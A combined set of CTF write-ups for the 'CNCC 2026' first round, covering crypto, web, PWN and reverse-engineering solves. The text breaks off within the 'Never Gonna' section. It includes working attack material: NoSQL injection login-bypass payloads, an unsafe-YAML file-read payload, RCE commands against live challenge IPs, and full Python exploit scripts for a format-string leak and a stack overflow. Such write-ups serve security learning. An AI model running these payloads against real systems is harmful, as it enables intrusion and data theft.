---
title: "CNCC 2026 Combined CTF Writeups"
ctf: "CNCC 2026"
scope: "FirstRound and FinalRound"
---

# CNCC 2026 Combined CTF Writeups

This book combines every available FirstRound and FinalRound challenge writeup. It preserves existing evidence and verification language, redacts known login passwords outside CTF flags, and omits the requested excluded challenge. No date metadata is included.

## How the challenges generally work

These maps are a friendly guide to the recurring solve patterns in this book. The chapters that follow provide the challenge-specific evidence, commands, and verification notes.

![Web, Crypto, and PWN challenge pathways](diagrams/web-crypto-pwn-pathways.svg)

![Reverse, Forensics, and Team Work challenge pathways](diagrams/reverse-forensics-team-pathways.svg)

# Part I - First Round

## Contents

| # | Challenge | Category |
|---:|---|---|
| 1 | Apsara PhotoBomb | Crypto |
| 2 | Curve Collapse | Crypto |
| 3 | DESRemix | Crypto |
| 4 | Rainbow Box | Crypto |
| 5 | Twin Polaroids | Crypto |
| 6 | ICMP Industries | Web |
| 7 | NOSQL-INjection | Web |
| 8 | OVERCLOCK / YamalBio | Web |
| 9 | Talk to me babe | Web |
| 10 | Angry Employee | Web |
| 11 | Can see, Can't have | Web |
| 12 | Claw | PWN |
| 13 | Off the Record | PWN |
| 14 | PressF | PWN |
| 15 | Senpai Notice Me | PWN |
| 16 | SpeedRun | PWN |
| 17 | Death Note | Reverse Engineering |
| 18 | Never Gonna | Reverse Engineering |
| 19 | Stonks | Reverse Engineering |
| 20 | ZaWarudo | Reverse Engineering |
| 21 | ClickFix | Forensics |
| 22 | Cake | Forensics |
| 23 | Ghost Command Level 2 | Team Work |
| 24 | Trakoun Financial Incident | Team Work |

## Crypto

### 1. Apsara PhotoBomb

#### 1. What the challenge actually is

A crypto/steganography hybrid built around encrypted raw RGB image frames. The frames were encrypted with a stream cipher in CTR mode, and the keystream material is reused between pairs of frames — the classic two-time-pad mistake, but applied to photographs instead of text. Because raw RGB frames are highly structured, XORing two ciphertexts that share a keystream cancels the keystream and leaves a *visual* XOR of the two plaintext frames, which is still readable. The flag itself is hidden one layer deeper: rendered as a 5x7 bitmap font in the red-channel LSB of each frame's footer.

#### 2. Initial inspection and reconnaissance

The challenge folder holds several encrypted "roll" files (`roll_01.enc`, `roll_03.enc`, `roll_05.enc`, `roll_07.enc`, ...). The starting move was to look for repeated dimensions, repeated counters, or a known flag marker in raw XOR output between pairs of encrypted frames.

#### 3. Important observations

- A direct search for the expected flag prefix inside single ciphertexts and simple decrypted-looking byte streams produced nothing.
- Paired frames share dimensions: the pairs of interest decode at `480x640` (rolls 01/03) and `400x768` (rolls 05/07).
- XORing a matching pair cancels the keystream and leaves a human-inspectable image; the footer rows of those images carry the flag chunks as a red-channel LSB bitmap font.

#### 4. A meaningful wrong turn or pivot

The pivot was recognizing CTR keystream reuse as the intended weakness. Searching individual ciphertexts for `MPTC{` was a dead end; the useful signal only appears once two same-keystream frames are XORed together.

#### 5. Vulnerability or weakness

CTR-mode keystream reuse across multiple encrypted frames (nonce/keystream reuse). XOR of two ciphertexts equals XOR of the two plaintexts, destroying confidentiality without recovering the key.

#### 6. Exploitation or flag-recovery process

1. XOR `roll_01.enc` with `roll_03.enc`.
2. Interpret the result in the second frame's dimensions, `480x640`.
3. Read the red-channel LSB footer for the first flag chunk.
4. XOR `roll_05.enc` with `roll_07.enc`.
5. Interpret the result in the second frame's dimensions, `400x768`.
6. Read the red-channel LSB footer for the second chunk; the two chunks join into the full flag.

#### 7. Proof and final flag

The solver wrote the XOR images to disk and printed the flag on rerun during the 2026-06-28 verification pass:

```text
MPTC{n0nc3_r3u53_xor_b0th_ph0t0s_4nd_5ee_th3_4p54r4}
```

#### 8. Complete attack/recovery chain

```
encrypted rolls -> pair frames by shared dimensions -> XOR ciphertext pair (keystream cancels)
    -> render visual XOR at known dimensions -> read red-channel LSB footer (5x7 bitmap font)
    -> join two chunks -> flag
```

#### 9. Reproduction

```bash
python3 FirstRound/Crypto/AquaraPhotoBomb/solve.py
```

#### 10. Tools used

- `python3` (custom `solve.py` performing frame XOR and LSB footer decoding)

#### 12. Verification notes

Verified solved by rerun on 2026-06-28 per `FirstRound/WriteUP/verification_status_2026-06-28.md`: the solver wrote the XOR images and printed the flag locally. The remaining claims in this section are artifact-supported by `FirstRound/Crypto/AquaraPhotoBomb/writeup.md`; no remote target is involved.




> Normalized evidence: [FinalRound/WriteUP/_build/first_round.md](_build/first_round.md)  
Original source: [FirstRound/Crypto/AquaraPhotoBomb/writeup.md](../../FirstRound/Crypto/AquaraPhotoBomb/writeup.md)

---


### 2. Curve Collapse

#### 1. What the challenge actually is

A discrete-log challenge on a genus-2 hyperelliptic curve that looks hard until the curve's special structure is noticed. The given curve is `y^2 = f(x)` with `deg(f) = 6`, and the challenge data provides a generator divisor `G`, a target divisor `Q` (in Mumford representation), and encrypted flag material. A naive Jacobian DLP attack is not practical — the solve depends on transforming the curve into a form where it collapses onto elliptic quotients.

#### 2. Initial inspection and reconnaissance

The starting point was parsing the curve parameters, generator divisor, target divisor, and the encrypted flag values from the challenge data, and assessing the DLP directly.

#### 3. Important observations

- Treating the genus-2 Jacobian as a generic hard DLP is not practical.
- After shifting `x` by a constant `c`, the defining polynomial takes the special form:

```text
f(x + c) = 1 + A*x^6
```

- That special form collapses the Jacobian through two elliptic quotient curves:

```text
E1: Y^2 = A*X^3 + 1
E2: Y^2 = X^3 + A
```

- The group order on these quotients is `p + 1`, which is smooth — so Pohlig-Hellman applies.

#### 4. A meaningful wrong turn or pivot

The pivot was the coordinate shift by `c`: once `f` becomes `1 + A*x^6`, the genus-2 problem splits into two tractable elliptic-curve DLPs instead of one intractable Jacobian DLP.

#### 5. Vulnerability or weakness

Special-form hyperelliptic curve (`1 + A*x^6`) whose Jacobian is isogenous to a product of elliptic curves with smooth group order — the DLP reduces to two easy Pohlig-Hellman computations.

#### 6. Exploitation or flag-recovery process

1. Parse the Mumford divisors `G` and `Q`.
2. Shift the curve by `c`.
3. Map `G` and `Q` to the two elliptic quotients.
4. Solve both elliptic-curve DLPs with Pohlig-Hellman.
5. Combine the two residues with CRT.
6. Try the CRT representatives below `p`; the second one decrypts the XOR stream keyed by `SHA256(str(secret))`, revealing the flag.

#### 7. Proof and final flag

Solver output on the 2026-06-28 verification rerun (recovered `k1`, `k2`, and `secret`):

```text
[+] FLAG: MPTC{my_fri3nd_15_n0t_4_g3n1u5}
```

#### 8. Complete attack/recovery chain

```
genus-2 curve -> shift x by c -> f = 1 + A*x^6 -> split into elliptic quotients E1, E2
    -> smooth order p+1 -> Pohlig-Hellman on both quotients -> CRT combine
    -> secret -> SHA256 XOR-stream decrypt -> flag
```

#### 9. Reproduction

```bash
python3 FirstRound/Crypto/CurveCollapse/solve.py
```

#### 10. Tools used

- `python3` with Sage-style number theory (Pohlig-Hellman, CRT) inside `solve.py`

#### 12. Verification notes

Verified solved by rerun on 2026-06-28: the solver recovered `k1`, `k2`, `secret` and printed the flag (see `FirstRound/WriteUP/verification_status_2026-06-28.md`). Everything else here is artifact-supported by `FirstRound/Crypto/CurveCollapse/writeup.md`; no remote target was involved.



> Normalized evidence: [FinalRound/WriteUP/_build/first_round.md](_build/first_round.md)  
Original source: [FirstRound/Crypto/CurveCollapse/writeup.md](../../FirstRound/Crypto/CurveCollapse/writeup.md)

---


### 3. DESRemix

#### 1. What the challenge actually is

A DES-themed crypto challenge ("remix") where the final recovered plaintext is the flag. That is the honest limit of what the workspace records: the challenge folder contains only the recovered `flag.txt` and a short writeup — no original challenge files and no solve script survive.

#### 3. Important observations

- The folder holds the final recovered `flag.txt` but no solver or challenge material, so the individual DES steps cannot be reconstructed cleanly from local evidence.
- The combined solved-challenges report explicitly chose to document the verified recovered artifact rather than invent the missing details.

#### 7. Proof and final flag

Stored recovered artifact (`FirstRound/Crypto/DESRemix/flag.txt`):

```text
MPTC{0t_m34n_s3cur3_p9_s3t_ultr4_s3cur3_:))))}
```

#### 9. Reproduction

```bash
cat FirstRound/Crypto/DESRemix/flag.txt
```

#### 12. Verification notes

Artifact-verified only. Per `FirstRound/WriteUP/verification_status_2026-06-28.md`, `Crypto/DESRemix/flag.txt` and `writeup.md` exist but there is no original challenge file or solve script in the folder, and no rerun is possible. The flag is recorded as the solved artifact; the solve path itself is undocumented.



> Normalized evidence: [FinalRound/WriteUP/_build/first_round.md](_build/first_round.md)  
Original source: [FirstRound/Crypto/DESRemix/writeup.md](../../FirstRound/Crypto/DESRemix/writeup.md)

---


### 4. Rainbow Box

#### 1. What the challenge actually is

An image challenge where the obvious approach — visual steganography on the final rendered RGB image of `rainbow_box.png` — yields nothing. The challenge clue points at image *planes*: each RGB bitplane contains one noisy character, and denoising the bitplanes reveals the flag characters in RGB channel/bit order.

#### 3. Important observations

- Splitting the PNG into its 24 RGB bitplanes and denoising each (blur/autocontrast to suppress random pixel noise) reveals one hidden glyph per plane.
- Reading the non-noise planes in order gives:
  - `R0-R6`: `MetaCTF`
  - `G0-G6`: `{fly-bi`
  - `B0-B6`: `tpl4ne}`
- `R7`, `G7`, and `B7` are filler/noise planes.

#### 6. Exploitation or flag-recovery process

1. Download `rainbow_box.png`.
2. Split the image into RGB bitplanes.
3. Blur/autocontrast each bitplane to suppress random pixel noise and reveal the hidden glyph.
4. Read the planes in channel/bit order and concatenate.

#### 7. Proof and final flag

Expected solver output recorded in the writeup:

```text
[+] FLAG: MetaCTF{fly-bitpl4ne}
```

The script also writes `bitplane_proof_sheet.png` showing the denoised bitplanes.

```text
MetaCTF{fly-bitpl4ne}
```

#### 8. Complete attack/recovery chain

```
rainbow_box.png -> split into 24 RGB bitplanes -> denoise each plane -> read glyphs R0-6/G0-6/B0-6
    -> concatenate in order -> flag
```

#### 9. Reproduction

```bash
python3 FirstRound/Crypto/RainbowBox/solve.py
```

#### 10. Tools used

- `python3` (custom bitplane split/denoise script, `solve.py`)

#### 12. Verification notes

Artifact-supported only, and with an important honesty caveat: the recorded flag is `MetaCTF{fly-bitpl4ne}`, **not** the CNCC `MPTC{...}` format — this challenge bundle appears to originate from a different event, and the flag is preserved verbatim from `FirstRound/Crypto/RainbowBox/writeup.md` rather than normalized. The challenge does not appear in the 2026-06-28 verification rerun list, and the remote source of the PNG is long gone, so no fresh verification was performed.



> Normalized evidence: [FinalRound/WriteUP/_build/first_round.md](_build/first_round.md)  
Original source: [FirstRound/Crypto/RainbowBox/writeup.md](../../FirstRound/Crypto/RainbowBox/writeup.md)

---


### 5. Twin Polaroids

#### 1. What the challenge actually is

A layered crypto challenge combining RSA and AES-CTR, with a second RSA layer hidden inside the decrypted payload. The challenge provides RSA values, AES-CTR parameters, image dimensions, and helper scripts. The endgame: recover an RSA prime from a leaked high half, decrypt an AES key, decrypt an image payload, and then break three low-exponent RSA ciphertexts found in the plaintext tail.

#### 2. Initial inspection and reconnaissance

The inspection covered `output.txt`, the RSA values, AES-CTR parameters, image dimensions, and the provided Sage/Python solvers in the challenge folder.

#### 3. Important observations

- The plain Python helper in `dist/solve.py` treats the hint directly as a private exponent and fails with an integer-size error — that path is wrong.
- The root `flag.txt` was stale: it contained the ClickFix flag, not this challenge's crypto flag. The real artifact is `dist/flag.txt`.
- The hint is the **high half of a prime**, which is exactly the setting Coppersmith's theorem is built for.

#### 4. A meaningful wrong turn or pivot

Two pivots, both documented: abandoning the Python helper that misread the hint as a private exponent, and discarding the stale root `flag.txt` in favor of the Sage solver path (`solve.sage`).

#### 5. Vulnerability or weakness

- RSA with a leaked high half of a prime → Coppersmith small-roots recovery of the full prime.
- Low public exponent (`e = 3`) with the same message encrypted under three different moduli → Hastad broadcast attack via CRT plus an integer cube root.

#### 6. Exploitation or flag-recovery process

1. Coppersmith recovers the RSA prime from its leaked high half.
2. RSA decryption recovers the AES key.
3. AES-CTR decrypts the image payload.
4. The decrypted tail contains three low-exponent RSA ciphertexts of the same message.
5. Hastad CRT combines them; an integer cube root recovers the flag.

#### 7. Proof and final flag

Stored solved artifact (`FirstRound/Crypto/TwinPolaroids/dist/flag.txt`):

```text
MPTC{c0pp3rSm1th_m33ts_h4St4d_4t_4ngk0r_W4t}
```

#### 8. Complete attack/recovery chain

```
leaked prime high half -> Coppersmith -> full prime -> RSA decrypt -> AES key
    -> AES-CTR decrypt image payload -> tail holds 3 x RSA(e=3) ciphertexts
    -> Hastad CRT + integer cube root -> flag
```

#### 9. Reproduction

```bash
sage FirstRound/Crypto/TwinPolaroids/solve.sage
```

The stored solved artifact:

```bash
cat FirstRound/Crypto/TwinPolaroids/dist/flag.txt
```

#### 10. Tools used

- `sage` (Coppersmith small roots, CRT, integer roots)
- `python3` helper scripts in the challenge folder

#### 12. Verification notes

Artifact/writeup verified per `FirstRound/WriteUP/verification_status_2026-06-28.md`: the existing flag is `MPTC{c0pp3rSm1th_m33ts_h4St4d_4t_4ngk0r_W4t}`, but the Sage solver was **not** rerun in that pass (Sage-dependent), so this is "probably solved but needs proof." The stale root `flag.txt` caveat above comes from the combined report and is worth respecting if the folder is revisited.

> Normalized evidence: [FinalRound/WriteUP/_build/first_round.md](_build/first_round.md)  
Original source: [FirstRound/Crypto/TwinPolaroids/writeup.md](../../FirstRound/Crypto/TwinPolaroids/writeup.md)

---


## Web

### 6. ICMP Industries

#### Category
Web

#### Summary
The profile URL exposes a numeric profile ID. Changing `/profile/13/` to other
IDs reveals another user's profile without authorization. Profile `6` is the
intended clue profile: `Mr. McFlags` with username
`you_are_now_a_1337_url_h4x0r`. The homepage contact form then exposes the flag
as a placeholder value.

#### Steps
1. Open the supplied profile URL and note the numeric ID:
   `/icmpwebsite/profile/13/`.
2. Enumerate nearby IDs.
3. Visit `/icmpwebsite/profile/6/` and identify the clue profile
   `Mr. McFlags`.
4. Inspect `/icmpwebsite/`; the contact form phone field has
   `placeholder="flag:sneaky_submission"`.

#### Reproduce
```bash
python3 FirstRound/Web/Chall/ICMPIndustries/solve.py
```

Expected output:
```text
[+] Found profile 6: Mr. McFlags / you_are_now_a_1337_url_h4x0r
[+] FLAG: flag:sneaky_submission
```

#### Flag
flag:sneaky_submission

> Original evidence: [FirstRound/Web/Chall/ICMPIndustries/writeup.md](../../FirstRound/Web/Chall/ICMPIndustries/writeup.md)

---


### 7. NOSQL-INjection

#### Category

Web

#### Summary

The note app used NoSQL-style queries even though the prompt joked about
PostgreSQL. The login endpoint accepted operator objects, so a password filter
like `{"$ne": null}` bypassed authentication. After logging in as the hidden
system account, the profile update endpoint allowed mass assignment of
`username` and `isAdmin`. Renaming the hidden user bypassed the admin list
redaction and revealed the `flag` field.

#### Reproduction

Run the solver with a fresh CTFd authorization value:

```bash
CTFD_AUTHORIZATION='ctfd_...' python3 Web/Chall/NOSQL-INjection/solve.py
```

The important requests are:

```json
{"username":{"$nin":["janedoe","notadmin","dennieisdaneth"]},"password":{"$ne":null}}
```

Then:

```json
{"username":"visiblehuh","name":"System Account","email":"system@indigonotes.io","isAdmin":true,"status":"active"}
```

Finally log in as `visiblehuh` with:

```json
{"username":"visiblehuh","password":{"$ne":null}}
```

Requesting `/api/users` now returns the renamed hidden record with its flag.

#### Flag

```text
MPTC{mforst3r1ng_n0sql_1nj3ct10n_in_2026_97745cd52}
```

> Original evidence: [FirstRound/Web/Chall/NOSQL-INjection/writeup.md](../../FirstRound/Web/Chall/NOSQL-INjection/writeup.md)

---


### 8. OVERCLOCK / YamalBio

#### Category
Web (Final Round)

#### Summary
A two-service web challenge: a PHP login page (Overclock Cyber Café) on port 8080 acting as a reverse proxy, and a FastAPI/GraphQL backend (YamalBio) on port 8000. The PHP front-end is a red herring. The real vulnerability chain involves:

1. **Service discovery** — Port 8000 exposes the FastAPI backend directly
2. **IDOR** — `/api/users/{id}` lacks authorization checks, leaking privileged users' `sign_key`
3. **JWT forgery** — The leaked `sign_key` is used as the HS256 JWT secret
4. **GraphQL mutation** — `submitBio` + `commitBio` triggers unsafe YAML deserialization
5. **Arbitrary file read** — YAML payload uses `builtins.open` to read `/F L A G .md`

#### Steps

##### 1. Reconnaissance
- Port scan reveals port 8000 running `uvicorn` (Python ASGI server)
- `/openapi.json` exposes the full REST + GraphQL API schema
- Endpoints: `/api/signup`, `/api/login`, `/api/users/{id}`, `/graphql`

##### 2. IDOR on User Endpoint
- Register and login to obtain a valid JWT containing `user_id`, `name`, `sign_key`
- `GET /api/users/{id}` accepts any authenticated user's token to read any user
- Users 1 (`scout_1`) and 2 (`scout_2`) have `can_edit_yaml_bio: true` and expose their `sign_key`

##### 3. JWT Forgery
- Each user's JWT is HS256-signed with their `sign_key` (MD5 hash) as the secret
- Forge a JWT for `scout_1` using the leaked `sign_key`

##### 4. GraphQL YAML Deserialization
- Scout users can call `submitBio` and `commitBio` GraphQL mutations
- `commitBio` deserializes the submitted YAML using Python's unsafe `yaml.load()`
- Craft a YAML payload using `builtins.open` to read files:

```yaml
flag1: !<tag:yaml.org,2002:python/object/apply:builtins.next> [!<tag:yaml.org,2002:python/object/apply:builtins.open> ["/F L A G .md"]]
```

##### 5. Flag Extraction
- After committing the YAML payload, query `playerBio { personalInfo }` to read the deserialized file content
- The flag appears in the `flag1` field

#### Reproduce
```bash
python3 FirstRound/Web/Chall/Overclock/solve.py --target http://54.151.159.120:8000
```

#### Vulnerabilities Exploited
- **IDOR (CWE-639)**: `/api/users/{user_id}` lacks per-user authorization
- **JWT Secret Exposure (CWE-798)**: `sign_key` used as JWT secret is exposed in API responses
- **Insecure Deserialization (CWE-502)**: Unsafe `yaml.load()` via GraphQL `commitBio` mutation
- **Exposed Internal Service**: Port 8000 directly accessible without authentication

#### Flag
MPTC{Y_que_fue_no_hiciste_na}

> Original evidence: [FirstRound/Web/Chall/Overclock/writeup.md](../../FirstRound/Web/Chall/Overclock/writeup.md)

---


### 9. Talk to me babe

#### Category

Web

#### Summary

The live challenge gateway is:

```bash
https://challenges.cncc-2026.xyz/25
```

After refreshing the CTFd API token, the gateway returned a live challenge
instance:

```bash
curl https://challenges.cncc-2026.xyz/25 -H "Authorization: $(cat token)"
```

```text
Your challenge URL is:

http://54.169.143.135:5519
```

The app is a Next.js App Router site. Its HTML contains `__next_f`, and the
server returns `X-Powered-By: Next.js`, so the React Server Components exploit
in `react2shell.py` gives command execution as root.

#### Current Evidence

The old raw target from previous recon is still unrelated to the current live
instance:

```text
18.138.199.71:80   open    openresty / Nginx Proxy Manager default page
18.138.199.71:81   open    Nginx Proxy Manager API 2.15.1
18.138.199.71:3005 filtered
18.138.199.71:8000 closed
```

The default NPM page appears for guessed hostnames, so direct raw-IP access does
not expose the current challenge app.

The live instance scan showed:

```text
54.169.143.135:5519 open unknown / Next.js HTTP app
```

#### Solver

Get the instance URL:

```bash
curl -sS https://challenges.cncc-2026.xyz/25 -H "Authorization: $(cat token)"
```

Verify RCE:

```bash
python3 Web/Chall/TaklTOme/react2shell.py \
  -u http://54.169.143.135:5519 \
  -c 'id' \
  -v
```

Locate the flag file:

```bash
python3 Web/Chall/TaklTOme/react2shell.py \
  -u http://54.169.143.135:5519 \
  -c 'pwd; whoami; ls -la /; true' \
  -v
```

The root directory contains:

```text
/.flag-d338ff60c6c3ec01530f3c0a267ea6f9.txt
```

Read it:

```bash
python3 Web/Chall/TaklTOme/react2shell.py \
  -u http://54.169.143.135:5519 \
  -c 'cat /.flag-d338ff60c6c3ec01530f3c0a267ea6f9.txt' \
  -v
```

#### Flag

```text
MPTC{N0_talk_to_me_you_read_my_m1nd_77b794d259}
```

> Original evidence: [FirstRound/Web/Chall/TaklTOme/writeup.md](../../FirstRound/Web/Chall/TaklTOme/writeup.md)

---


### 10. Angry Employee

- **Category:** Web
- **Folder:** `Web/Chall/AngryEmployee`
- **Core idea:** The password manager has BOLA/IDOR on `GET /api/users/:id/credentials`. A normal member token can read the fired employee vault directly.
- **Flag:**

```text
MPTC{y0u_d3s3rve_1t_4_firing_m3}
```

**Evidence capture:**

![Angry Employee proof](../../FirstRound/WriteUP/evidence/angry-employee-proof.png)

> Original evidence: [FirstRound/WriteUP/final_combined_writeup.md](../../FirstRound/WriteUP/final_combined_writeup.md)

---


### 11. Can see, Can't have

- **Category:** Web
- **Folder:** `Test/CNCC-Test/Can_see_Can't have`
- **Core idea:** Path traversal only listed directories, but the reflected `path` value was evaluated as a Go template with Echo context bound as `.`. Calling `{{.File "/flag.txt"}}` streamed the flag file.
- **Flag:**

```text
MPTC{1_c@n_g3t_4nyth1ng_w1th_SST1}
```

**Evidence capture:**

![Can see, Can't have proof](../../FirstRound/WriteUP/evidence/can-see-proof.png)

> Original evidence: [FirstRound/WriteUP/final_combined_writeup.md](../../FirstRound/WriteUP/final_combined_writeup.md)

---


## PWN

### 12. Claw

#### Category

PWN

#### Summary

The remote service reads a move into a stack buffer and echoes it as a C string.
By sending longer input, adjacent stack bytes leak; at offset 72 the saved control
data can be overwritten. Returning to `0x401a33` reaches the real jackpot
routine. The nearby routine at `0x4019e4` prints a decoy flag and explicitly
rejects it with `No. Not that one. Skill issue.`

#### Technique

1. Connect to the service and observe the single input prompt.
2. Send varying input lengths and notice non-input bytes printed after the move.
3. Use the leak to identify static code pointers, then overwrite the return
   address with the hidden win routine.
4. Payload:

```text
"A" * 72 + p64(0x401a33)
```

#### Usage

```bash
python3 PWN/Claw/solve.py
```

#### Flag

```text
MPTC{th3_cl4w_w4s_r1gg3d_4ll_4l0ng_gg}
```

> Original evidence: [FirstRound/PWN/Claw/writeup.md](../../FirstRound/PWN/Claw/writeup.md)

---


### 13. Off the Record

#### Summary

An "anonymous tip line" service has a classic format string bug in its `tip`
command (`printf(user_input)`). The flag is read from `flag.txt` into a fixed
`.bss` buffer at startup, so we leak the PIE base and then read that buffer
directly with `%s` — no need to satisfy the "press credentials" publish gate.

#### Solution

##### Step 1: Find the vulnerability

The menu offers `tip`, `store`, `read`, `unredact`, `publish`. Probing shows:

- `store <id>`/`read <id>` mask the index mod 8 (`store 100`→slot 4, `read -1`→slot 7) — bounded, a red herring.
- `tip <text>` prints our input verbatim: `tip %p %p %p` leaks stack values → **format string**. Our buffer sits at argument offset **8** (`tip AAAAAAAA%9$p` shows `AAAA` at arg 8).

In the binary, `main` reads the flag at startup:

```
fgets(buf=PIE+0x42e0, 0x80, fopen("flag.txt"))
```

So the flag (the "do-not-publish drawer") is already resident in memory at
`PIE_base + 0x42e0`. Protections are Full RELRO + canary + PIE, but we never
need a write — just an arbitrary read.

##### Step 2: Leak PIE base, then read the flag buffer

`%110$p` leaks `main` (`PIE_base + 0x11c0`). Then place the flag address at
arg 9 and dereference it with `%9$s`. The address ends in `0xe0` (only trailing
null bytes), so it survives the service's null-terminating input parser.

```python
from pwn import *
import sys, os
context.log_level = 'warn'

MAIN_OFFSET = 0x11c0   # %110$p leaks main
FLAG_OFFSET = 0x42e0   # .bss buffer that fgets() fills from flag.txt

if len(sys.argv) > 1 and sys.argv[1] == 'remote':
    p = remote('56.10.9.206', 1338)
else:
    p = process(os.path.abspath('./off_the_record'))

# 1) leak PIE base
p.recvuntil(b']> ')
p.sendline(b'tip %110$p')
p.recvuntil(b'[PRINTED]: ')
leak = int(p.recvuntil(b'\n', drop=True).strip(), 16)
base = leak - MAIN_OFFSET
flag_buf = base + FLAG_OFFSET
log.warn('base=%#x flag_buf=%#x', base, flag_buf)
assert flag_buf & 0xff, "leading null byte would truncate input"

# 2) arbitrary read of the flag buffer via %9$s
p.recvuntil(b']> ')
p.sendline(b'tip %9$sAAAA' + p64(flag_buf))
p.recvuntil(b'[PRINTED]: ')
print(p.recvuntil(b'\n', drop=True))
p.close()
```

Output:

```
base=0x5bbbf022a000 flag_buf=0x5bbbf022e2e0
b'MPTC{th3_1nt3rn_15_n0t_g3tt1ng_4_r41s3}AAAA\xe0\xe2"\xf0\xbb['
```

(The trailing `AAAA\xe0...` is the format-string padding/address echoed after the flag.)

> Note: the leak argument index is layout-sensitive. The solver auto-scans for
> the local binary and uses the live-server index `%110$p` for `--remote`.

#### Flag

```
MPTC{th3_1nt3rn_15_n0t_g3tt1ng_4_r41s3}
```

> Original evidence: [FirstRound/PWN/OfftheRecord/writeup.md](../../FirstRound/PWN/OfftheRecord/writeup.md)

---


### 14. PressF

#### Category

PWN

#### Summary

The service leaks 16 bytes from its random state before command handling. Those
bytes seed a custom ARX hash that builds the command-byte permutation and the
XOR stream for encrypted payloads. Rebuilding the same state locally lets the
solver send valid encrypted commands and reach the flag path.

#### Reproduce

The remote target from the challenge notes was:

```bash
nc 47.128.14.16 1342
```

Use the exploit helpers to derive the session state from the leak:

```bash
python3 PWN/PressF/exploit_auto.py 47.128.14.16:1342
```

The verified recovered flag is stored in `flag.txt`.

#### Flag

```text
MPTC{n0th1ng_3v3r_g03s_wr0ng_unt1l_1t_d035_F}
```

> Original evidence: [FirstRound/PWN/PressF/writeup.md](../../FirstRound/PWN/PressF/writeup.md)

---


### 15. Senpai Notice Me

#### Category

PWN

#### Summary

Although filed under PWN, this is a static binary-reversing solve. The solver
extracts compiler-emitted verifier tables from the binary, rebuilds the
substitution and round masks, then reverses five rounds of byte transforms to
recover the accepted input.

#### Reproduce

```bash
python3 PWN/SenpaiNoticeMe/solve.py PWN/SenpaiNoticeMe/senpai
```

Output:

```text
[+] FLAG: MPTC{n0t1c3d_m3_f1n4lly!!}
```

#### Flag

```text
MPTC{n0t1c3d_m3_f1n4lly!!}
```

> Original evidence: [FirstRound/PWN/SenpaiNoticeMe/writeup.md](../../FirstRound/PWN/SenpaiNoticeMe/writeup.md)

---


### 16. SpeedRun

#### Summary

A "100-hour RPG with an unskippable tutorial" service. The tutorial input has a
stack buffer overflow and there is a hidden `win()` function that opens and
prints `flag.txt`. The runner-tag prompt leaks a code pointer, defeating PIE, so
we redirect the tutorial's return address to `win()` — skipping the tutorial and
taking the world record.

#### Solution

##### Step 1: Recon

`checksec` on the stripped PIE binary: NX + Full RELRO + **No canary** + PIE.

Two useful primitives in the disassembly:

- The runner-tag handler echoes uninitialized stack memory (`Registered runner: %s`),
  which leaks a pointer to `main` (`PIE_base + 0x1532`) — beats PIE.
- The tutorial handler does `read(0, buf, 0x100)` into a `0x40`-byte stack buffer
  → overflow of the saved return address (offset **72**).
- A hidden function at offset **0x12a6** `open("flag.txt")` → `read` → `write`
  the contents — our `win()`.

##### Step 2: Leak PIE base and overwrite the return address

Leak `main` from the runner-tag echo, compute the base, then overflow the
tutorial buffer with a **partial overwrite** of the return address (low 2 bytes)
to land on `win()`. No canary means a straight overflow works.

```python
#!/usr/bin/env python3
import socket, struct, sys

MAIN_OFFSET = 0x1532   # leaked pointer -> main
WIN_OFFSET  = 0x12A6   # hidden open/read/print flag.txt
TAG_LEN     = 56       # bytes echoed back -> leak follows
RET_OFFSET  = 72       # tutorial buffer -> saved RIP

HOST, PORT = '47.128.14.16', 1337
s = socket.create_connection((HOST, PORT), timeout=8)

def until(marker):
    buf = b''
    while marker not in buf:
        buf += s.recv(1)
    return buf

# 1) leak: send exactly TAG_LEN bytes, the echo prints our bytes + a stack pointer
until(b'Enter your runner tag: ')
s.sendall(b'A' * TAG_LEN)
leak = until(b'> ')
start = leak.index(b'A' * TAG_LEN) + TAG_LEN
main = int.from_bytes(leak[start:start + 6].ljust(8, b'\x00'), 'little')
base = main - MAIN_OFFSET
win  = base + WIN_OFFSET
print(f'[+] main={main:#x} base={base:#x} win={win:#x}')

# 2) overflow tutorial buffer, partial-overwrite saved RIP -> win()
s.sendall(b'B' * RET_OFFSET + struct.pack('<H', win & 0xffff))

# 3) read the flag
s.settimeout(2)
data = b''
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass
print(data.decode(errors='replace'))
```

Output (rerun against the redeployed instance at `47.128.14.16:1337` — same
binary, only the leaked PIE base changes each connection):

```
[+] main=0x57e69820e532 base=0x57e69820d000 win=0x57e69820e2a6
  Tutorial complete. Now play the actual game for 100 hours.

  WORLD RECORD ACHIEVED!
  Final time: 0:00:01
  Flag:MPTC{sw34ty_p4lms_fr4m3_p3rf3ct_n3w_pb}
```

#### Flag

```
MPTC{sw34ty_p4lms_fr4m3_p3rf3ct_n3w_pb}
```

> Original evidence: [FirstRound/PWN/Speedrun/writeup.md](../../FirstRound/PWN/Speedrun/writeup.md)

---


## Reverse Engineering

### 17. Death Note

#### Category

Reverse Engineering

#### Summary

`death_note` is a stripped, statically linked Go ELF. The program checks a
30-byte name through reversible byte transforms. The obvious success branch
prints a decoy `wrong_p4g3` flag, but reversing the final target recovers the
real accepted value.

#### Technique

The verifier applies six rounds over 30 bytes:

1. substitute each byte through a 256-byte table
2. apply a forward prefix sum modulo 256
3. apply a backward prefix sum modulo 256
4. rotate left by the round rotation
5. XOR each byte with the round key

Each step is reversible, so `solve.py` extracts the embedded tables, walks the
rounds backward, and verifies the recovered bytes against the original binary.

#### Reproduce

```bash
python3 ReverseEnginner/Deathnote/solve.py ReverseEnginner/Deathnote/death_note
```

Output:

```text
[+] FLAG: MPTC{4ll_4cc0rd1ng_t0_k3ik4ku}
[+] binary verification: ok
```

#### Flag

```text
MPTC{4ll_4cc0rd1ng_t0_k3ik4ku}
```

> Original evidence: [FirstRound/Forensice/Chall/ReverseEnginner/Deathnote/writeup.md](../../FirstRound/Forensice/Chall/ReverseEnginner/Deathnote/writeup.md)

---


### 18. Never Gonna

#### Category

Reverse Engineering

#### Summary

`never_gonna` is a stripped 64-bit ELF built with PyInstaller. The embedded
Python script asks for a password and prints it as the flag if the checker
passes.

#### Technique

The PyInstaller archive contains a main script named `never_gonna`. After
extracting it and rebuilding a Python 3.11 `.pyc` header, the bytecode shows:

```python
SEED = b"never_gonna_give_you_up"
ENCODED = "S8Nny9a0FG5R9kr2BfGi14VnrXJVCkyk4MVJYBw="
ROLL = 75
```

The checker base64-decodes `ENCODED`, transforms the candidate, and compares the
result. The transform is:

```python
out[i] = raw[i] ^ sha256(SEED).digest()[i % 32] ^ prev
